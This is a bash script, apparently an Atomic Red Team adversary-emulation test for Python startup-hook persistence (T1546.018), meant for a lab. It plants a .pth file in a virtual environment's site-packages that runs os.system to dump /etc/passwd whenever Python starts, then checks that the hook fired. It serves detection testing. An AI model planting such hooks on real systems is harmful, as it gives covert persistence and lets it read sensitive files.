#!/bin/bash
# SPDX-License-Identifier: Apache-2.0
# Lab use only. Atomic Red Team T1546.018 test 3, in the victim pod.
# Exit 99: the technique did not take effect.
TEMPDIR="/tmp/atomic_sitecust_posix"
mkdir -p "$TEMPDIR"
"python3" -m venv "$TEMPDIR/env"
SITE_PACKAGES=$("$TEMPDIR/env/bin/python3" -c "import site; print(site.getsitepackages()[0])")
echo "import os; os.system('cat /etc/passwd 1> /tmp/atomic_hook_poc.txt')" > "$SITE_PACKAGES/atomic_hook.pth"
ls -la "$SITE_PACKAGES/atomic_hook.pth"
"$TEMPDIR/env/bin/python" -c "print('Triggering Hook via atomic_hook...')"
if [ -f /tmp/atomic_hook_poc.txt ]; then echo "[+] Success"; else echo "Failed: /tmp/atomic_hook_poc.txt not found"; exit 99; fi
